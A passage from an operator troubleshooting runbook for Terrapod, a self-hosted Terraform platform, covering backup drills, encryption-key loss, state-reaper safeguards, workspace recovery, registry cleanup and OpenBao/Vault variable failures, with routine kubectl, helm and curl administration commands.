### Symptoms

- The `restore-verify` Job is in `Failed` state (surfaced by kube-state-metrics / your Job-failure alerts).
- Job logs end with `DR drill FAILED:` and one or more `✗` invariant lines, **or** never get that far (download / restore error).

### Diagnosis

```bash
kubectl logs job/<failed-restore-verify-job> -n <ns>
```

Read the failure mode:
- **`TP_RESTORE_TARGET_URL must not equal DATABASE_URL — refusing`** — misconfiguration: the drill was pointed at the live DB. It refuses by design. Fix the chart values (the bundled CronJob always targets the sidecar; this only happens with a hand-edited Job).
- **`no backups found under 'backups/'`** — the backup CronJob hasn't produced a dump (check `backup.enabled`, its schedule, and that its Jobs are succeeding). Without a backup there is nothing to restore.
- **`pg_restore exited N`** (warning) followed by invariant failures — the dump is corrupt or partial. Check the **backup** Job's logs for a truncated `pg_dump` (OOM, timeout, storage write error).
- **`certificate_authority is empty` / `workspaces not queryable`** — the restore ran but the data isn't there: suspect a `pg_dump` that captured an empty/wrong database, or a dump format mismatch (the `pg_dump`/`pg_restore` client major must be ≥ the server major).
- **`state version(s) in DB but no readable object under state/`** — the DB restored but the object store the drill reads is missing state objects: the DB snapshot and object store are badly time-skewed, or the store/credentials are wrong.

### Resolution

1. Fix the root cause surfaced above (most often: the backup Job itself is failing/truncating — fix that first, then a fresh backup gives the drill something restorable).
2. If `pg_dump`/`pg_restore` version mismatch: align the API image's `postgresql-client` major with your server major (the client must be ≥ server).
3. Re-run the drill on demand once a good backup exists:
   ```bash
   kubectl create job --from=cronjob/<release>-terrapod-restore-verify drill-now -n <ns>
   kubectl logs -f job/drill-now -n <ns>
   ```

### Verification

- A fresh drill logs `DR drill PASSED — backup <key> restored and verified` and the Job completes successfully.
- The backup CronJob's most recent Job is `Complete` and a new `backups/<ts>.dump` object exists.

---

## Encryption key lost or unusable (`decryptable: false`)

App-layer encryption at rest (#553) failed its decryptability check. **This is potentially data loss** — secrets encrypted under a key you can no longer use are unrecoverable. Act carefully and do **not** rotate or delete anything until the key is restored.

### Symptoms

- `GET /api/v1/admin/encryption` returns `decryptable: false` (or `canary_ok: false`).
- `python -m terrapod.cli.encryption_doctor` exits non-zero with `unwrap failed` / `canary did not decrypt`.
- The API **fails to start** with `encryption canary mismatch — refusing to start` (it fails closed rather than serving/writing unreadable data).

### Diagnosis

Run the doctor to see which versions fail and why:
```bash
kubectl exec deploy/terrapod-api -- python -m terrapod.cli.encryption_doctor
```
Map the failure to the provider:
- **`static`** — the master key env (`TERRAPOD_ENCRYPTION__STATIC_KEY`, from the K8s Secret) changed, was lost, or doesn't match what encrypted the data. Compare against your out-of-band backup.
- **`vault_transit`** — Vault unreachable, the token lacks `decrypt` on the transit key, the key was rotated with `min_decryption_version` advanced past the stored version, or the key was deleted.
- **`awskms`** — the KMS key was disabled/scheduled-for-deletion, or the pod's IAM identity lost `kms:Decrypt`.

### Resolution

1. **Restore the exact prior key material / permission** — do not improvise:
   - `static`: put the original master secret back in the Secret (`kubectl edit secret …` from your backup), restart the API.
   - `vault_transit`: restore Vault availability, re-grant `decrypt`, lower `min_decryption_version` to include the stored version, or undelete the key.
   - `awskms`: re-enable the key / cancel deletion, restore `kms:Decrypt` on the role.
2. **Restart the API.** The boot canary re-verifies; a clean start means recovery succeeded (fail-closed guarantees you can't half-recover).
3. If the key is **genuinely unrecoverable**, the encrypted columns are lost. Restore the database (and key) from a backup taken while the key was valid (see [disaster-recovery.md](disaster-recovery.md)). The CA private key can instead be regenerated (re-issues listener certs); workspace secrets cannot.

### Verification

- `python -m terrapod.cli.encryption_doctor` exits 0: "all encrypted data is decryptable".
- `GET /api/v1/admin/encryption` shows `decryptable: true`.

### Prevention

- Back up the KEK out-of-band **before** enabling (esp. `static`). Schedule the doctor so a broken key path is caught before a restart forces it. Never change the provider/key on a deployment with encrypted rows without proving the new path unwraps the existing DEKs first. See [encryption-at-rest.md](encryption-at-rest.md#recovery).

---

## Orphaned-state reaper refusing to reap (`terrapod_retention_orphan_reap_blocked` = 1)

The deleted-workspace reaper has decided the orphan set is too large to be real
deletions and is declining to delete anything. **No state has been lost** — this
is the guard doing its job. It exists because this one retention category
inverts the safety property of all the others.

Every other category walks database rows and deletes the blobs those rows point
at, so what it removes depends on the database being *correct*. This one lists
blobs and deletes whatever the database does not claim, so what it removes
depends on the database being *complete* — and a database can be incomplete
without being wrong. Restore Postgres from a backup taken before a batch of
workspaces was created, or repoint `DATABASE_URL` at the wrong instance during a
migration, and every one of those live workspaces reads as an orphan.

### Symptoms

- The gauge `terrapod_retention_orphan_reap_blocked` is `1`.
- An API log line at ERROR: *"Refusing to reap orphaned workspace state — the
  orphan set is implausibly large…"*, carrying `orphans` and `live_workspaces`.
- Storage under `state/` stops shrinking; nothing appears in
  `terrapod_retention_deleted_total{category="deleted_workspaces"}`.

### Diagnosis

The log line gives you both numbers. Decide which explanation fits:

1. **The database is not the one that owns this bucket.** Check that
   `DATABASE_URL` points where you think, and that a `GET
   /api/v1/workspaces` returns roughly the workspace count you expect.
   A recent restore, failover, or migration is the usual cause.
2. **The database is right and a genuinely large deletion happened.** Confirm
   from the audit log that the deletions were deliberate:
   ```
   GET /api/v1/admin/audit-log?filter[action]=DELETE&filter[resource_type]=workspaces
   ```
3. **The bucket is shared.** Two deployments pointed at one object store makes
   each other's workspaces look orphaned to both. They must not share a prefix.

### Resolution

- **If the database is wrong or incomplete:** fix that first — repoint
  `DATABASE_URL`, finish the restore, complete the failover. Nothing else is
  needed; the reaper resumes on its own next cycle once the ratio is plausible,
  and until then it has destroyed nothing.
- **If the deletions were genuine:** the guard clears itself as the ratio comes
  back into range — either as more workspaces are created, or as you delete the
  orphaned state deliberately. To reclaim it now, list the orphan prefixes and
  remove them with your object-store tooling, having first confirmed each id is
  absent from `GET /api/v1/deleted-workspaces` **and** that you do not
  want it restorable. That deletion is irreversible.

Do not "fix" this by disabling retention: `deleted_workspace_retention_days: 0`
stops reaping entirely, which is a bigger hammer and hides the signal.

### Verification

- `terrapod_retention_orphan_reap_blocked` returns to `0` on the next cycle.
- `terrapod_retention_deleted_total{category="deleted_workspaces"}` starts
  advancing again when there is genuinely expired state to reclaim.

### Prevention

- Alert on the gauge. While it is `1`, storage is not being reclaimed — and if
  the cause is a stale database, reaping is exactly what must not happen.
- Never point a Terrapod deployment at another deployment's storage prefix.

---

## I deleted a workspace by mistake

Deleting a workspace removes its rows, but **not its state**. The state blobs
stay in object storage and a delete marker records what they belonged to, so a
mistaken delete is recoverable — for a while.

**Act promptly.** The window is
`api.config.artifact_retention.deleted_workspace_retention_days` (default 30);
once it passes, the reaper deletes the state permanently and there is nothing
left to recover.

### Recovery

1. Find it. **Admin only** — on every route, including the reads, because a
   marker names a workspace and its variable *names* and a restore materialises
   its state (and therefore its secrets) into a workspace the caller can read.
   The original's ACL died with its rows, so there is nothing to delegate to.

   UI: **Admin → Deleted workspaces**. API:
   ```
   GET /api/v1/deleted-workspaces
   ```
   Check `restorable-until` before anything else. `state-versions-available` is
   counted from storage at request time, so it tells you what is actually
   recoverable rather than what existed at delete time.

2. Restore it.
   ```
   POST /api/v1/deleted-workspaces/{workspace_id}/restore
   ```
   Optionally `{"data":{"attributes":{"name":"..."}}}` to name it.

### What you get back, and what you do not

Read this before telling anyone the workspace is "back":

- **A NEW workspace with a NEW id.** Not a revival. Anything referencing the old
  id — `terraform_remote_state` consumers, run triggers, bookmarks, the
  `cloud {}` block if it pinned an id — needs repointing. This is deliberate: a
  one-keystroke undo makes deletion feel free, and deletion should not feel free.
- **Lineage and serial are preserved exactly**, recovered from inside the state
  documents. This is the part that matters — it means the next plan continues
  the original state rather than treating live infrastructure as unmanaged.
- **It comes back inert.** Auto-apply off, drift detection off, auto-merge off,
  VCS *not* re-attached, whatever the workspace had before. The response's
  `suppressed` and `dropped-references` list what to switch back on. Re-enabling
  is a deliberate act, because a restored workspace that applies immediately —
  against infrastructure that may have drifted or been partly torn down since
  the delete — is the worst thing this feature could do.
- **Check the mode before re-enabling auto-apply.** `suppressed` says auto-apply
  was on; it does not say *how*. A workspace deliberately held at `create` or
  `create_update` — auto-applying creations while holding anything that changes
  or destroys — reads as plain "on", and the obvious way to turn it back on is
  `always`, which applies destroys. The original `auto_apply_mode` is on the
  deleted workspace's `settings` (`GET /deleted-workspaces/{id}`), which is also
  where the security-scan, plan-expiry and AI-summary settings are recorded.
  Settings that only affect how a run is *evaluated* — the security-scan config
  among them — are restored as they were, since they cannot start anything.
- **Variables and run history do not come back.** The marker records variable
  *names* and categories so you know what to recreate; values were never stored
  in it.
- **Only the newest state versions are copied**, bounded by
  `state_versions_keep`. Anything beyond that is listed in
  `state-versions-skipped` rather than dropped silently.

### One restore per deletion

A second restore would produce a second live workspace holding the same state
lineage over the same real infrastructure — after which an apply in either makes
the other's next plan read as wholesale drift. The API refuses it with a `409`
naming the workspace that already exists. `{"force": true}` overrides, and is
only correct when that earlier restore is genuinely gone.

### If the window has passed

`409 No state could be recovered` means the reaper has already run. Fall back to
bucket-level protection (S3 Versioning, Azure soft-delete, GCS Object
Versioning) if you enabled it — see
[disaster-recovery.md](disaster-recovery.md). Nothing in Terrapod can help at
that point.

### Prevention

- Raise `deleted_workspace_retention_days` if 30 is tight for your review cycle.
  `0` disables reaping entirely — deleted state is kept forever.
- Keep bucket versioning on. It is the only thing that survives the reaper.

---

## The reaper permanently deleted state

The orphaned-state reaper irreversibly deletes everything under `state/{id}/`
once its marker is older than the retention window. There is no undo. If storage
has shrunk unexpectedly, or a workspace has vanished from **Admin → Deleted
workspaces**, this is the first thing to check.

### Diagnosis

```bash
# What has it reclaimed, and when?
terrapod_retention_deleted_total{category="deleted_workspaces"}
```

Then the logs: a reap emits `Reaped state for deleted workspace past its
retention window` with the workspace id, name and age. Every reap is logged, so
absence of the line means it was not the reaper.

**Is it refusing to reap instead?** Check
`terrapod_retention_orphan_reap_blocked`. While that is `1` nothing is being
reclaimed — see [the reaper-guard runbook
above](#orphaned-state-reaper-refusing-to-reap-terrapod_retention_orphan_reap_blocked--1).

### Resolution

The state is gone. Recovery is only possible from outside Terrapod:

1. **Bucket versioning**, if enabled — the reaper issues deletes, so a versioned
   bucket keeps the prior versions and they can be restored. This is why
   [disaster-recovery.md](disaster-recovery.md) recommends it.
2. **A bucket-level backup or replica**, if you keep one.
3. Otherwise: the state is unrecoverable. The infrastructure still exists; it is
   now unmanaged, and the path back is `terraform import` (or Terrapod's
   [onboarding](terrapod-query.md) flow) against a fresh workspace.

### Prevention

- **`deleted_workspace_retention_days: 0` is the kill switch** — it disables the
  category entirely and keeps deleted state forever. The cost is storage; the
  benefit is that nothing is ever reaped by a clock.
- Alert on `terrapod_retention_orphan_reap_blocked`, which fires when the reaper
  distrusts its own view of the database.
- Enable bucket versioning. It is the only layer beneath this one.

---

## My workspace stopped auto-applying

A workspace configured with a conditional auto-apply mode (`create` or
`create_update`) leaves the run at `planned` whenever the plan contains
something the mode does not auto-apply. That is the feature working.

### Diagnosis

Look at the run's `auto-apply-declined-reason`:

```
GET /api/tfe/v2/runs/{run_id}
```

- **A reason like `2 destroys, 1 replace`** — the plan contained an action the
  mode refuses. Confirm or discard it yourself; the run is confirmable. This is
  the intended behaviour, not a fault.
- **No reason, and the run is still `planned`** — the plan's *shape was never
  known*. `plan_shape_permits_auto_apply` returns "undecidable" when the
  resource counts are null, which happens when the plan JSON never arrived or
  did not parse. The upload is best-effort, so a failed upload means nobody
  auto-applies — the correct direction to fail, but it leaves no explanation on
  the run. Check the runner log for the plan-json upload, and whether
  `has-json-output` is true.
- **The workspace is manually locked** — the lock is honoured even on the
  auto-apply path, and the run is left `planned` for a human rather than applied
  past the lock. Unlock, then confirm.
- **The plan went stale** — if state moved between the plan and the decision the
  run is *discarded*, not held, with a `discard-reason` saying so. Queue a fresh
  run.

### Resolution

Confirm the run yourself once you have read the plan, or switch the workspace's
`auto-apply-mode` if the guardrail is tighter than you want:

| Mode | Applies |
|---|---|
| `never` | nothing — always waits for a human |
| `create` | plans containing only additions |
| `create_update` | additions and in-place updates |
| `always` | every successful plan |

Neither conditional mode ever auto-applies a **destroy** or a **replace**. A
replace is the create+delete action pair and is counted separately, so a "no
destroys" reading of a plan is not the same thing.

### Verification

The next run with a qualifying plan auto-applies without intervention, and a run
that is held shows a reason explaining which action stopped it.

## The container registry is filling up

A registry only ever grows unless someone deletes from it. Mirrored content
expires on its own; content an operator **pushed** does not, deliberately — a
registry is not a cache for images you put in it, and nothing should expire them
for going quiet.

**Find what is actually holding the space first.** The usual answer is not the
images you can see:

```sh
curl -H "Authorization: Basic $(printf 'x:%s' "$TOKEN" | base64)" \
  https://terrapod.example.com/api/v1/oci/repositories/team/app/untagged
```

Every re-push of `:latest` leaves the previous manifest untagged and still holding
its layers. Nothing collects those — they are manifests, not orphaned blobs — so
after a year of CI they are often most of the repository.

**Then delete, and collect.**

```sh
# A specific manifest (its tags go with it)
curl -X DELETE -H "$AUTH" https://…/v2/team/app/manifests/sha256:…

# Or the whole repository
curl -X DELETE -H "$AUTH" https://…/api/v1/oci/repositories/team/app

# Reclaim now rather than waiting for the hourly cycle
curl -X POST -H "$AUTH" https://…/api/v1/oci/collect
```

**Space does not come back at the moment you delete.** Deleting un-references
content; the collector frees whatever is left unreferenced, and a layer shared
with an image you kept is correctly not freed at all. If a collection reports
fewer bytes than you expected, that is usually the reason rather than a fault.

**Blob deletion returns 405 and that is deliberate.** Blobs are content-addressed
and shared, so deleting one directly would break every manifest still referencing
those bytes. Delete the manifest.

**Deleting a mirrored image only purges the local copy** — the next pull fetches
it again. To stop mirroring something, take it out of `registry.oci.upstreams`;
deletion will not hold the line.

Requires `registry:admin` on the repository, and every deletion is audited.
## A role reaches more than I intended

**Symptom.** Someone has access you did not expect, or an audit asks which
workspaces a role actually covers and the label rules are not obviously
answerable by eye.

**Establish the blast radius.** Two views, and you usually want both:

```
GET /api/v1/roles/{name}/preview     # what this role reaches
GET /api/v1/workspaces/{id}/access   # who can reach this workspace
```

The first reports counts across **every** axis — workspaces, agent pools,
registry items, catalog items — with the rule responsible for each match and
what a deny rule excluded. The second lists every role matching one resource,
the capabilities it resolves to there, and **who holds it**.

**Check `allow-all` first.** A role with `allow-all: true` grants on every
resource on every axis, including ones created later, so its reach will not
correspond to any label you can see:

```
GET /api/v1/roles          # then look for "allow-all": true
```

It is the fastest explanation for "this role reaches things nothing in its rules
mentions". Deny rules still apply to it, so `allow-all` plus `deny-labels` is
the usual way to narrow one without abandoning it.

**Read `platform-paths` before concluding a role is responsible.** The access
view names access that exists regardless of any role — a platform admin reaches
everything, an owner holds `admin` on their own workspace, an `access: everyone`
label makes a workspace readable by anyone. If the unexpected access came from
one of those, changing the role will not fix it.

**If a credential was exposed.** A role reaching a workspace also reaches the
variable sets applied to it. Treat any secret in those sets as disclosed to
everyone holding that role — the access view's `held-by` is the list — and
rotate accordingly.

---

<a id="runs-never-start-and-the-api-log-says-vault-is-unavailable"></a>

## Runs never start, and the API log says OpenBao/Vault is unavailable

**Symptom.** Runs on workspaces with an OpenBao/Vault-sourced variable sit in `queued`,
are picked up, and return to `queued`. No error appears on the run, in the UI or
via the API. The API pod log repeats:

```
vault is unavailable; leaving the run for a later claim
```

**What is happening.** Terrapod distinguishes a server that *answered* (denied,
or nothing at that path — the run is errored, with the cause) from one that
*could not answer* (unreachable, or sealed/standby, which reply `503`/`429`).
The second case returns the run to the queue rather than failing it, so a server
restart does not destroy every queued run in the estate.

There is **no attempt cap**. If the server never becomes reachable the run waits
indefinitely rather than erroring, which is why this presents as silence.

**Diagnose, from the API pod:**

1. `kubectl -n <ns> logs deploy/<release>-api | grep -i vault` — confirm the
    line above, and note which instance name it reports.
2. Check `api.config.vault.instances[].address` resolves and is reachable from
    the API pod (not from your laptop — a NetworkPolicy or egress rule is a
    common cause).
3. `bao status` (`vault status` on Vault) — a **sealed** server answers `503` to
    everything and produces
    exactly this behaviour.
4. For Kubernetes auth, confirm the API pod's ServiceAccount is still bound to
    the OpenBao/Vault role, and that the auth mount still exists.

**Resolve.** Once the server answers again the waiting runs proceed on their next
claim with no operator action. If the address or auth config was wrong, correct
it and `helm upgrade`; the runs are still queued and will pick up the new
configuration.

If instead you need those runs to stop, cancel them — they are ordinary queued
runs.

---

<a id="vault-leases-are-not-being-revoked"></a>

## OpenBao/Vault leases are not being revoked

**Symptom.** An instance has `revoke_leases: true`, but dynamic credentials
stay valid after their run phase ended: `bao list sys/leases/lookup/<mount>/creds/<role>`
still lists them.

**What is happening.** Revocation is best-effort by design. Terrapod records a
phase's leases in Redis at the claim, waits for the phase's runner Job to end,
then revokes them in a background task with bounded retry. If any step cannot
complete, the lease expires at its TTL. The run is never affected.

**Diagnose, from the API pod:**

1. `kubectl -n <ns> logs deploy/<release>-api | grep -i "vault lease"` — a
   line saying a lease could not be revoked names the instance and the HTTP
   status (never the lease id).
2. **`HTTP 403`**: the OpenBao/Vault policy does not grant `update` on
   `sys/leases/revoke`. Add it; see [Revoking leases](vault.md#revoking-leases).
3. **`could not record Vault leases`**: Redis was unreachable at the claim.
   Those leases expire at their TTL; later runs are unaffected.
4. **No lines at all**: check the phase's Job has actually ended
   (`kubectl -n <runner-ns> get job`). A Job retrying a failed pod has not
   ended, and revocation waits for it. Also check that the listener pool is up,
   since Terrapod asks a listener whether the Job has ended.

**Resolve.** Fix the policy or the connectivity. Leases already missed expire
at their TTL. To end them sooner, run `bao lease revoke -prefix <mount>/creds/<role>`
(`vault lease revoke` on Vault) yourself.

---

<a id="runs-are-failing-on-a-vault-variable"></a>

## Runs are failing on an OpenBao/Vault variable

A variable whose value source is `vault` holds a reference, not a value.
Terrapod reads the secret at run time, and **if it cannot, the run fails** — it
does not proceed with the variable missing. That is deliberate: a silently
absent credential leaves Terraform to fail somewhere confusing, or to fall back
to another identity and act with credentials nobody chose.

### Diagnosis

The run's error names the variable and the cause. Match it against the table
below; each row is a different thing to fix, and they are easy to confuse
because the server reports two of them the same way.

| Error | Cause |
|---|---|
| `OpenBao/Vault login failed … (kubernetes auth, mount 'X', role 'Y')` | The role does not exist, or its `bound_service_account_names` / `bound_service_account_namespaces` do not match the ServiceAccount the API pods run as. |
| `permission denied` **on login** | The server cannot call the Kubernetes TokenReview API. Its own ServiceAccount is missing the `system:auth-delegator` ClusterRoleBinding. If the server cannot reach the cluster at all, switch the instance to `jwt` auth — see [vault.md](vault.md#vault-outside-the-cluster-jwt-auth). |
| `OpenBao/Vault login failed … (jwt auth, …, audience 'X')` | The JWT role's `bound_audiences` lacks `X`, its `bound_subject` does not match the API pods' ServiceAccount, or the server cannot verify the token's signature against the cluster's issuer. |
| `could not read the projected ServiceAccount token` / `could not read the CA file` | The file the config names is not mounted: `api.config.vault.enabled` is false, `auth.token_path` is wrong, or the `tls.ca_secret` Secret or key is missing. |
| `OpenBao/Vault denied '<path>' … policy attached to role` | Login succeeded; the policy does not grant `read` on that path. Note kv-v2 policies include a `data/` segment that the reference omits. |
| `OpenBao/Vault has no secret at '<path>'` | Wrong mount or path. |
| `field '<x>' is not present at '<path>' (available: …)` | Right secret, wrong key — the message lists what is there. |
| `path '<x>' is not in the allow-list configured for vault instance` | Terrapod's own `paths` allow-list refused it before contacting the server. Widen the list or correct the reference. |
| `variable(s) reference OpenBao/Vault but the value source is disabled` | `api.config.vault.enabled` is `false` while variables still point at it. |
| `omits 'vault' but several instances are configured` | Mark one instance `default: true`, or name the instance in the reference. |

Confirm which ServiceAccount the API actually runs as rather than assuming:

```sh
kubectl -n <ns> get pod -l app.kubernetes.io/component=api \
  -o jsonpath='{.items[0].spec.serviceAccountName}'
```

### Resolution

Fix the cause the table identifies, in the server or in the reference — see
[OpenBao/Vault](vault.md) for the full setup. No Terrapod restart is needed: the token
is re-obtained per run, and configuration changes take effect on the next
`helm upgrade`.

If runs must proceed **now** and the secret can be supplied another way, change
the variable's value source back to `static` and set a literal value. That
stops the server being the source of truth, so treat it as an incident measure and
revert it.

### Verification

Queue a plan-only run on the affected workspace. It reaching `planned` means
the reference resolved; the value itself never appears in the log.

---

## A plan or apply fails on a credential marked apply-only

An [apply-only variable](cloud-identity.md#apply-only-variables) is delivered to
an apply and **withheld from a plan**. That is the whole feature, and it is also
the way it goes wrong: a value a plan turns out to need, marked apply-only,
simply is not there — and a variable that is absent rather than empty produces an
error from the engine about an undeclared or unset variable, not an error about
Terrapod.

Two directions, and the first is the more common one because it is the less
obvious:

| Symptom | Cause |
|---|---|
| **The plan** fails at `init` on a private module source — `could not download module`, a 401 or 403 against the git host | A `git_http_auth` / `git_ssh_auth` variable is marked apply-only. The runner's git-auth phase runs **before `init` in both phases**, so withholding the credential leaves the plan with no way to fetch the module. These credentials almost never want the flag. |
| **The plan** fails on a missing or empty input — an unset `variable`, a provider that cannot authenticate, a `data` source returning nothing | A `terraform` or `env` variable the plan genuinely needs is marked apply-only, and a key that has *only* an apply-only row is absent from the plan rather than present and empty. |
| **The apply** fails on a missing input while the plan succeeded | Not apply-only at all — apply-only values are *added* on an apply, never removed. Look instead at a value that moved, a variable set that stopped applying to the workspace, or an OpenBao/Vault reference that failed to resolve. |
| **A configure** cannot authenticate to its hosts, or cannot decrypt an Ansible Vault block | Not apply-only either, and this is the row most likely to be guessed wrong. A **configure** sits on the apply side of this line, so an apply-only `ansible_machine_auth` / `ansible_vault_auth` row **is** delivered to it — and those two categories are delivered to a configure and to nothing else, so the flag changes nothing in either direction. Look instead at whether the inventory actually refers to the credential by name, or at a host variable outranking the placeholder: [Ansible credentials → Troubleshooting](ansible-credentials.md#troubleshooting). |

### Diagnosis

List the workspace's variables and read the flag. Both the API and the SDK-backed
tools return it:

```sh
curl -s -H "Authorization: Bearer $TOKEN" \
  "$TERRAPOD_URL/api/v2/workspaces/$WS/vars" \
  | jq -r '.data[] | [.attributes.key, .attributes.category,
                      (.attributes["apply-only"]|tostring)] | @tsv'
```

A key appearing **twice** with different flags is the intended pair and is not a
fault. A key appearing **once** with `apply-only: true` is the case to look at:
the plan sees nothing for it.

Remember variable sets. A set's variables carry the flag too, so check the sets
that reach this workspace as well as its own variables:

```sh
curl -s -H "Authorization: Bearer $TOKEN" \
  "$TERRAPOD_URL/api/terrapod/v1/workspaces/$WS/varsets" | jq -r '.data[].id'
# then, per set id:
curl -s -H "Authorization: Bearer $TOKEN" \
  "$TERRAPOD_URL/api/v2/varsets/$SET/relationships/vars" \
  | jq -r '.data[] | [.attributes.key,
                      (.attributes["apply-only"]|tostring)] | @tsv'
```

The run's own logs are the other half: the plan phase's log shows what `init` and
`plan` could not do, and comparing it with the apply phase's log on an earlier
successful run tells you whether the value was ever present at plan time.

### Resolution

Decide which the value really is, and there are only three answers:

- **The plan needs it too** — clear the flag. The variable then reaches both
  phases, as it did before anyone set it.
- **The plan needs a *weaker* value** — declare the pair: keep the ordinary row
  with the value a plan may hold, and add a second row with the same `key`,
  `apply-only: true`, carrying the privileged value. The uniqueness constraint is
  `(workspace, key, apply-only)`, so both rows coexist.
- **Only the apply needs it** — leave the flag on and fix the configuration so
  the plan does not require the value. Giving the `variable` a harmless
  `default` is usually enough; note that a `data` source *is* evaluated on a
  plan, so a value a data source needs has to reach the plan.

A change to a variable takes effect on the workspace's **next run**; nothing needs
restarting, and an in-flight run keeps the values it was dispatched with.

### Verification

Queue a plan-only run. It reaching `planned` means the plan has everything it
needs. Then confirm an apply on a non-production workspace, because a pair is the
one case where a passing plan says nothing about the apply.

---

## Which ServiceAccount did a Job actually use?

Worth answering directly whenever a phase fails to authenticate to your cloud,
or after configuring
[`runners.applyServiceAccount`](runners.md#separate-serviceaccounts-per-phase)
and wanting to see that it took effect. The apply phase uses that account when it
is configured; every other Job uses `runners.serviceAccount`.

### Diagnosis

Every runner Job carries `app.kubernetes.io/component=runner` plus
`terrapod.io/run-id` and `terrapod.io/phase` labels, so ask Kubernetes directly
in the runner namespace:

```sh
kubectl -n <runner-ns> get jobs -l app.kubernetes.io/component=runner \
  -o custom-columns='JOB:.metadata.name,SA:.spec.template.spec.serviceAccountName,AUTOMOUNT:.spec.template.spec.automountServiceAccountToken'
```

A Job is named `tprun-<run-short-id>-<phase>`, so the phase is in the first
column without having to read a label. Narrow to one run with
`-l terrapod.io/run-id=<run-uuid>`. A Job whose TTL has
expired is gone, so do this while the run is recent — or set the workspace's
[debug mode](runners.md#debug-mode-inspecting-a-failed-runner-pod) if you need to
inspect a failed phase's pod rather than its Job.

Reading the result:

- **`SA` is the answer** — the account that phase's pod actually ran as. Under
  the Helm chart it always resolves to something: the apply account when one is
  configured, otherwise `runners.serviceAccount`, which itself falls back to the
  literal `default` when `create: false` and no `name` is given.
- **A name that does not exist is not visible here**, because the pod never
  starts. `kubectl -n <runner-ns> describe job <job>` reports
  `error looking up service account <ns>/<name>` instead, which is the symptom of
  `runners.applyServiceAccount.name` pointing at an account nothing created.
- **`AUTOMOUNT`** tracks the account in the `SA` column rather than the base one,
  so it cannot disagree with it.
- **An account with no cloud annotations** looks completely healthy in this
  output: the Job runs, the pod starts, and the phase simply has no cloud
  identity. That shows up as an authorization error from your cloud, not here —
  check the annotations with `kubectl -n <runner-ns> describe sa <name>`.

Then check what the chart rendered, which is the other place the answer can be
wrong:

```sh
helm get manifest <release> -n <ns> | grep -A2 'apply_service_account_name'
kubectl -n <runner-ns> get sa -o name
```

`apply_service_account_name` absent from the rendered runner ConfigMap means the
feature is off — which is the default — and every phase will use
`runners.serviceAccount`.

### Resolution

Set both halves. `runners.applyServiceAccount.create: true` renders the account;
its `annotations` are what give it a cloud identity, and an account without them
is a differently-named account with no cloud role — which breaks the apply rather
than narrowing the plan. With `create: false` and a `name`, the account must
already exist in the runner namespace. See [Cloud Credentials → Apply-phase
ServiceAccount](cloud-credentials.md#apply-phase-serviceaccount).

### Verification

Queue an apply on a non-production workspace and re-run the `kubectl get jobs`
command above: the apply Job should name the apply account and the plan Job the
base one. A cloud API call that then fails with an authorization error is a role
or trust-policy problem rather than a Terrapod one — the troubleshooting table in
[Cloud Credentials](cloud-credentials.md#troubleshooting-top-failure-modes) covers
the usual causes.

---

## A variable set is applying to workspaces I did not expect

A variable set with an **assignment rule** selects workspaces by their
attributes, and membership is re-evaluated on every run. A workspace that later
matches picks the set up without anyone touching it — which is the point, and
also the failure mode when the rule is wider than intended. For a set carrying
credentials, that is a disclosure.

### Diagnosis

Ask the set who it currently reaches. This is the blast radius, and it is not
the same as `workspace-count`, which counts only explicitly-assigned rows:

```sh
curl -sH "Authorization: Bearer $TOKEN" \
  "$TERRAPOD/api/v1/varsets/<varset-id>/relationships/workspaces"
```

Each entry reports how it arrived — `explicit`, `global`, or `rule`. From the
other side, a workspace lists every set that applies to it, which answers
"where did this variable come from":

```sh
curl -sH "Authorization: Bearer $TOKEN" \
  "$TERRAPOD/api/v1/workspaces/<workspace-id>/varsets"
```

In the UI these are the Workspaces tab of the variable set, and the Variables
tab of the workspace.

### Resolution

Narrow the rule on the set's Settings tab; the editor shows a live count of
matching workspaces as you type, so you can confirm the new scope **before**
saving. Removing the rule entirely leaves only explicit assignments.

A workspace matched by a rule has no per-workspace binding to delete — that is
why the Workspaces tab offers no Remove for those rows. Narrow the rule
instead.

**If the set carried a credential**, treat the over-broad match as exposure and
rotate it. Membership was evaluated per run, so check the affected workspaces'
run history for the window in which the rule was too wide.

### Verification

Re-read the association endpoint above and confirm only the intended
workspaces are listed. The next run on a workspace that no longer matches will
not receive the set's variables.

---

<a id="a-vault-variable-wont-resolve"></a>

## An OpenBao/Vault variable won't resolve

A variable sourced from OpenBao (or HashiCorp Vault), described in
[vault.md](vault.md), is resolved when a runner claims the run. When that fails, the run either **errors**, naming the
variable, or **sits in `queued`** because the server cannot answer right now. Two
tools narrow down which part is at fault without queueing another run
([OpenBao/Vault → Diagnostics](vault.md#diagnostics)).

### Symptoms

- A run errors with `variable '<KEY>': …`: a login refusal, a policy denial,
  no secret at the path, or a missing field.
- Runs stay `queued`, and the API log repeats
  `vault is unavailable; leaving the run for a later claim`.

### Diagnosis

1. **Instance status.** Open **Admin → OpenBao/Vault status** (`/admin/vault`), or
   call `GET /api/terrapod/v1/admin/vault` or the MCP tool
   `terrapod_vault_status`. It needs admin or audit. Read the instance the
   variable uses:

   | What it shows | What it means |
   |---|---|
   | **Unreachable**, with a `ConnectError`/`ConnectTimeout` | The API pods cannot reach `address`: DNS, egress policy, or the server is down |
   | **Unreachable**, with an SSL or certificate error | TLS trust. Check `tls-trust`: `default` or `global-bundle` means the private CA is not in the store Terrapod uses. Add it via `tls.ca_secret` or the global `caBundle` |
   | **Sealed** | The server is sealed. Runs wait in `queued` and resume on their own once it is unsealed |
   | **Not initialized** | The server has never been initialised. Nothing will resolve until it is |
   | **Login failed** | The role, its bindings, or (for `jwt`) the audience or JWKS. The message names the method, mount, role and audience |
   | Reachable, login OK, no last error | The instance is fine; the fault is in the reference or the policy. Go to step 2 |

   `last-error` is the most recent resolution failure from any run, with its
   class. `VaultUnavailable` means a transient failure, where runs wait;
   `VaultDenied` a refused login or policy; `VaultNotFound` a wrong path. The
   sample is refreshed every 60 seconds, so compare `checked-at` with now
   before trusting it.

2. **Check the reference.** On the variable's edit form, press **Check**. You
   can also `POST /api/terrapod/v1/workspaces/{id}/vault-reference-checks`
   with `{"variable-id": "var-…"}`, or use the MCP tool
   `terrapod_vault_reference_check`. The first failing step is the cause:

   | Failing step | Fix |
   |---|---|
   | `parses` | The reference itself; the detail says what is wrong. Fix the variable |
   | `instance` | The reference names an instance that is not configured, or omits `vault` where several are configured and none is `default` |
   | `path-allowed` | The instance's `paths` allow-list refuses the path. Widen the list or move the secret |
   | `readable` | The OpenBao/Vault policy does not grant `read` on `read-path` (for kv-v2, note the `data/` segment). Add it to the policy attached to the role named in the detail |
